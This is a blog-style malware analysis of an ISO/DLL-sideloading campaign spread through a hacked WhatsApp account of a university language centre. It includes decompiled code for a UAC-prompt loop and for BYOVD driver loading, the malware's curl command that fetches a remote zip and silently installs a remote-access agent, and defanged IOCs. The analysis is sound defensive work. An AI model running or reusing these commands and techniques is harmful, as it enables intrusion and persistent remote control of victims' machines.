---
title: "Brawijaya Language Case Compromised?!?!"
description: "An analysis of zip file that appears to be malware spreaded out by compromised WA contact of Brawijaya Language Center"
pubDate: "2026-12-22"
heroImage: "./assets/hero.png"
---

During my uni holiday, something happened to our BLC (Brawijaya Language Center), a service that provides TOEFL, IELTS, and other language tests. Their WhatsApp got hacked and the official number started sending a suspicious zip to its contacts. Out of curiosity, instead of ignoring those messages, I decided to analyze the malware 😹.

**Delivery**

The malware comes as a zip, and inside it there is an .iso file. The hacked contact tells the victim to open it on the desktop. Why? Because when you double-click .iso, Windows mounts it as a drive, kinda like a flash drive. Files inside an .iso also often bypass Mark-of-the-Web / SmartScreen checks, which is a common reason attackers like this format. Ref : https://g3tsyst3m.com/initial%20access/Gaining-Initial-Access-and-Outsmarting-SmartScreen/

Inside the mounted drive there are an .exe, a .dll, and a .dat. Honestly it's obvious this is malware, the exe filename alone is already suspicious 😹.

![alt text](./assets/image-2.png)

**What the malware does**

Unless you run the exe, there is no problem. But once you run it, the exe loads the .dll (I think this is DLL sideloading, because the dll is named after an open-source software, Krita). The exported function `krita_main` in the dll then does the real job:

1. **UAC spam.** If it's not running as administrator, it keeps asking for UAC confirmation (`runas`) again and again until the victim clicks Yes. Once elevated, it creates the mutex `Global\krita_elevated`.

```c
void krita_main(void)
{
  /* ... variable declarations ... */

  /* 1) Already elevated? */
  pvVar2 = GetCurrentProcess();
  BVar1 = OpenProcessToken(pvVar2,8,&local_d0);
  if (BVar1 != 0) {
    BVar1 = GetTokenInformation(local_d0,TokenElevation,&local_d8,4,(PDWORD)local_c8);
    if ((BVar1 != 0) && (local_d8.Value._0_4_ != 0)) {   // <-- token is elevated
      CloseHandle(local_d0);
      goto LAB_2cb5b2448;                                 // <-- jump to the "admin" branch
    }
    CloseHandle(local_d0);
  }

  /* 2) Fallback: is the user in the Administrators group? (SID S-1-5-32-544) */
  local_d8.Value[5] = '\x05';                             // <-- NT authority
  BVar1 = AllocateAndInitializeSid(&local_d8,'\x02',0x20,0x220,0,0,0,0,0,0,(PSID *)local_c8);
  if (BVar1 != 0) {
    CheckTokenMembership((HANDLE)0x0,(PSID)local_c8._0_8_,&local_dc);
    FreeSid((PSID)local_c8._0_8_);
    if (local_dc != 0) {
LAB_2cb5b2448:
      /* 3) Elevated: create the mutex, then run the payload */
      CreateMutexA((LPSECURITY_ATTRIBUTES)0x0,1,"Global\\krita_elevated");   // <-- mutex
      /* ... load_shellcode / inject_apc / protection_thread / install_agent_thread ... */
    }
  }

  /* 4) NOT elevated: UAC spam loop */
  do {
    while (pvVar2 = OpenMutexA(0x100000,0,"Global\\krita_elevated"), pvVar2 != (HANDLE)0x0) {
      CloseHandle(pvVar2);                                // <-- elevated copy is running,
      Sleep(0x5dc);                                       //     so just wait 1.5 s and check again
    }
    /* SHELLEXECUTEINFOA: fMask = SEE_MASK_NOCLOSEPROCESS,
       lpVerb = "runas" (0x2cb5b541d), lpFile = g_host (0x2cb6ee020) */
    BVar1 = ShellExecuteExA((SHELLEXECUTEINFOA *)local_c8);   // <-- UAC prompt
    if (BVar1 != 0) {
      WaitForSingleObject(local_60,3000);                 // <-- wait max 3 s
      CloseHandle(local_60);
    }
    Sleep(0x15e);                                         // <-- 350 ms, then ask again
  } while( true );
}
```

![alt text](./assets/image-1.png)

2. **Shellcode.** The dll decrypts the .dat (XOR with a 32-byte key). Inside there is a shellcode that is injected into `notepad.exe` via APC. The shellcode config points to the threat actor's C2 `103.112.97[.]249:10086`. I didn't see the connection dynamically, so I only say it's configured to connect there.

![alt text](./assets/image.png)

3. **Victim profiling.** The shellcode checks running processes for QQ, WeChat, Telegram, and some AV (360, Kaspersky, Defender, Huorong), plus it takes a screenshot. Probably this info is reported to the C2, so the operator knows who they infected.

4. **Backup access.** Another thread downloads a zip from `hxxps://888[.]kkkkwb[.]com/yinniaaa22[.]zip` into `C:\caaa`, then silently installs `UEMSAgent.msi` (ManageEngine Endpoint Central agent, a legit tool) with a config file and root certificates. I think the agent is pointed to the attacker's server for backup remote access, but I didn't download the zip so I can't confirm.

```bat
cmd.exe /c md C:\caaa 2>nul & cd /d C:\caaa & curl -L -o kouren.zip https://888.kkkkwb.com/yinniaaa22.zip & tar -xf kouren.zip & msiexec /i "C:\caaa\UEMSAgent.msi" /qn TRANSFORMS="C:\caaa\UEMSAgent.mst" ENABLESILENT=yes REBOOT=ReallySuppress INSTALLSOURCE=Manual SERVER_ROOT_CRT="C:\caaa\DMRootCA-Server.crt" DS_ROOT_CRT="C:\caaa\DMRootCA.crt" /l*v "C:\caaa\Agentinstalllog.txt"
```

**Evasion**

The dll changes Defender registry policies and disables the vulnerable driver blocklist. It also drops the Mihoyo driver `mhyprot2.sys` to `C:\ProgramData\shadi\` and loads it as a service, which is a BYOVD technique to kill AV processes from kernel mode.

```c
if (!file_exists(path)) {
    for (i = 0; i < 0x136078; i++)
        fputc(g_driver[i] ^ g_drvkey[i & 0x1f], f);   // drop driver
}
CreateServiceA(scm, "mhyprot2", "mhyprot2", ..., KERNEL_DRIVER, DEMAND_START, path);
StartServiceA(svc);
g_dev = CreateFileA("\\\\?\\mhyprot2", ...);
request_ioctl(0x80034000, init_blob, 0x10);             // handshake
NtQuerySystemInformation(SystemModuleInformation, ...); // find mhyprot2 base
read_kernel_memory(base + 0xa0e8, &ptr, 8);
read_kernel_memory(ptr, &g_seedmap, 0x9c0);
g_driver_ready = 1;
```

**IOCs** (defanged)

| Type | Value |
|---|---|
| C2 | `103.112.97[.]249:10086` |
| Download | `hxxps://888[.]kkkkwb[.]com/yinniaaa22[.]zip` |
| ZIP SHA-256 | `8907dfe94f2f0bc58979bf8a8c5c1279a715e57e9f30c423a3037902be7e8370` |
| ISO SHA-256 | `9d5a9d8f5d26daf1b932960c2fad71b392d1ca7eae252f4ddc6ede4a9be485b4` |
| EXE SHA-256 | `9b4695068516b75ef0b196ffef693284dffb03a0be17f68528a8e36a9e0c44c7` |
| DLL SHA-256 | `407bfcda2bac65cb4272569c6f03ce95d01da50e1e330a5410a32c2cf241126e` |
| DAT SHA-256 | `3d1d8245bc8799c070d7ed7a6260dd30dedfa0c842113be4403c772ea325e5db` |
| KRITA.DAT XOR key | `8bf6523ffbf5f0d3a2e7ba1584973052eada884b79a9e60f576a602eea22aada` |
| Shellcode SHA-256 |  `164333cdb377e1eff6c3fc8db9056235ab6d9f93291eadd65ab422f9bf7a9f55` |
| Mutex | `Global\krita_elevated` |
| Paths | `C:\ProgramData\shadi\mhyprot.sys`, `C:\caaa\` |
| Service | `mhyprot2` |

**MITRE ATT&CK (rough mapping)**
- T1574.002: DLL Side-Loading
- T1553.005: Mark-of-the-Web Bypass (ISO container)
- T1055.004: Asynchronous Procedure Call injection
- T1068: Exploitation for Privilege Escalation (vulnerable driver, BYOVD)
- T1562.001: Impair Defenses
- T1219: Remote Access Software

For fellow Brawijayans who accidentally ran that .exe and clicked YES on the UAC prompt, disconnect from the internet, end PDF_00123.EXE and the suspicious notepad.exe, delete the mhyprot2 service and the folders C:\caaa and C:\ProgramData\shadi, uninstall any ManageEngine/UEMS agent you didn't install, restore the Defender policy registry values, and change your passwords from another device. The safest option is to back up your files and reinstall Windows.

Anyrun Report : https://any.run/report/9b0129f2-2499-431a-a5d6-d75ee18c4e3b/summary/html